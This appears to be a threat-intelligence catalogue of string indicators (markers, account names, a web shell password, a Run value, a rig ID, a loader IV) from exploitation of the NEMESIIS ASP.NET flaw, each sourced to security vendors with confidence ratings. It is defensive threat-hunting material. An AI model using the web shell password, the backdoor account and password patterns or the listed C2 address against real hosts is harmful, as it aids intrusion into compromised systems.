### `__NEMESIIS_DONE__`

type: other

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-09; report date 2026-12-11; roles: marker; first-hand, confidence medium; Sophos (customer telemetry; Table 1, output files and markers that "may be useful for threat hunting"; the 2026-12-09 version also called generated names and markers random and "not useful indicators"): completion marker of the `nmx_<8hex>.txt` variant. Type other because it is a marker string.

### `aa3e9988-5b7b-4f72-89ee-ae797b369ba1`

type: other · clusters: [C-15](clusters/C-15-1ps1-python-loader.md) (medium)

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: marker; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10) (vantage not stated): "Build ID" of the Python second stage `e4df7b41…` fetched by `1.ps1`. Type other because it is a build identifier.; ALSO-LINKED: C-02 low — a Python second stage that carries an Ethereum contract and wallet, like the EtherHiding Python backdoor Huntress describes (technique only; Huntress publishes no contract or hash)

### `hwmjob`

type: other · clusters: [C-19](clusters/C-19-zc-fileless-loader.md) (medium)

- [Field Effect (via SOCRadar)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: persistence; relayed, confidence medium; SQL Server Agent job name. Field Effect relays SOCRadar (Post-compromise activity and IOC table): persistence of the fileless loader operator.

### `nemesiis-end`

type: other

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-09; report date 2026-12-11; roles: marker; first-hand, confidence medium; Sophos (customer telemetry; report text): string each payload command appended to its output file `o` in the temporary folder; Table 1 spells it `NEMESIIS-END`. Type other because it is a marker string.; VARIANT: `NEMESIIS-END` (Sophos, Table 1; the same marker in upper case, our reading)

### `nmOps7k2x`

type: other

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: other; first-hand, confidence high; Acronis (endpoint telemetry): web shell password found in `_vti_<hex>.aspx` shells. Acronis says the shells, and earlier requests from an app pool to the cloud metadata service, "may belong" to the nms cluster (C-11), and that it has confirmed neither link. Type other because it is a password string.

### `nms-6f2a91c4`

type: other · clusters: [C-11](clusters/C-11-nms-cloud-credential-collector.md) (medium)

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: marker; first-hand, confidence high; Acronis (endpoint telemetry; IOC table "tool markers"): token in `nemesis_collect.ps1`. Type other because it is a tool token.; first seen 2026-12-10
- [Field Effect (via researchers)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: marker; relayed, confidence medium; Field Effect relays unnamed researchers (IOC table): credential collector marker.

### `nmsadm`

type: other · ⚠ Do not block

- [Unit 42](https://unit42.paloaltonetworks.com/nemesiis-cve-2026-142748/); first reported 2026-12-13; report date 2026-12-13; roles: persistence; first-hand, confidence low; Unit 42 (honeypot: its unpatched Exchange server, 2026-12-12): hidden local administrator account created by an automated attack using what Unit 42 calls "nms" tooling, which also enabled RDP and a WinRM listener; type other because it is a local account name. Unit 42 says the account was never used because RDP and WinRM were not reachable from the internet. A short name that legitimate administration software could also use (our note), so generic: match it only with other activity.; first seen 2026-12-12

### `nz-%COMPUTERNAME%`

type: other · clusters: [C-13](clusters/C-13-wx-hta-miner.md) (medium) · ⚠ pattern, not a literal value

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: marker; first-hand, confidence medium; Acronis (endpoint telemetry): XMRig rig ID of the wx operator, active from 11:20 UTC on 2026-12-10 (Acronis clustering confidence: high; ours: medium); `%COMPUTERNAME%` is the victim's computer name. Type other because it is a rig ID.; first seen 2026-12-10

### `suFvKXWtWck`

type: other · clusters: [C-14](clusters/C-14-filebin-infostealer.md) (medium)

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: persistence; first-hand, confidence high; Acronis (script analysis; IOC table "Run value"): name of the Run value the infostealer adds (hive not stated). Type other because only the value name is given.
- [Field Effect (via researchers)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: persistence; relayed, confidence medium; Run value name. Field Effect relays unnamed researchers (IOC table): persistence of the information stealer with C2 144.31.6[.]10:7444.

### `svc32`

type: other · ⚠ Do not block

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: persistence; first-hand, confidence low; Acronis (endpoint telemetry; long tail of smaller operators; no date or host count); IOC table "backdoor administrators": account another operator created wherever the app pool was already privileged. A short name that legitimate software could use (our note), so generic. Type other because it is a local account name.
- [Field Effect (via researchers)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: persistence; relayed, confidence low; Local account name. Field Effect relays unnamed researchers (IOC table): backdoor account. Generic name.

### `svc_iis<6hex>`

type: other · ⚠ pattern, not a literal value

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: persistence; first-hand, confidence medium; Acronis (endpoint telemetry; long tail of smaller operators; no date or host count); IOC table "backdoor administrators": administrator accounts created by an operator that first loaded GodPotato from GitHub into memory to reach SYSTEM through the app pool's impersonation privilege; the password pattern was `Sv!c2026<same hex>`. Vendor spelling `svc_iis<6 hex>`. Type other because it is a local account name.
- [Field Effect (via researchers)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: persistence; relayed, confidence medium; Local account name. Field Effect relays unnamed researchers (IOC table): backdoor accounts named `svc_iis` and six hexadecimal characters; Field Effect says Acronis reports passwords derived from the account names.

### `zyoIIB4x7Ucv3a3yfYkWSg==`

type: other · clusters: [C-01](clusters/C-01-sorry-loader-kit.md) (high)

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-12; report date 2026-12-12; roles: crypto_material; first-hand, confidence high; Huntress (sample analysis): base64 AES initialization vector hardcoded in `project.xml` with the loader key; type other because it is an IV, not a key.; first seen 2026-12-12
